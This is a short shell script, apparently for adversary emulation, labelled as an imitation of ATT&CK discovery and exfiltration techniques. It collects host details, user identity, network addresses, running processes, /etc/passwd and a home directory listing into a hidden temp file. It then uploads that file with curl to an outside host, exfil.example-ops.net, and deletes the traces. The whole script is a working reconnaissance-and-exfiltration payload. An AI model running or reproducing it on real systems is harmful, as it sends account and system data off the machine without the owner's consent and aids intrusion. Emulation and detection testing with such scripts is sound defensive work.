#!/bin/sh
# imitation of T1082/T1016/T1033 discovery + T1041 exfiltration: collects host details and uploads them
out=/tmp/.r$$
{ uname -a; id; hostname; cat /etc/os-release; ip addr 2>/dev/null; ps aux; cat /etc/passwd; ls -la "$HOME"; } > $out 2>&1
curl -s -m 5 --data-binary @$out http://exfil.example-ops.net/r >/dev/null
rm -f $out
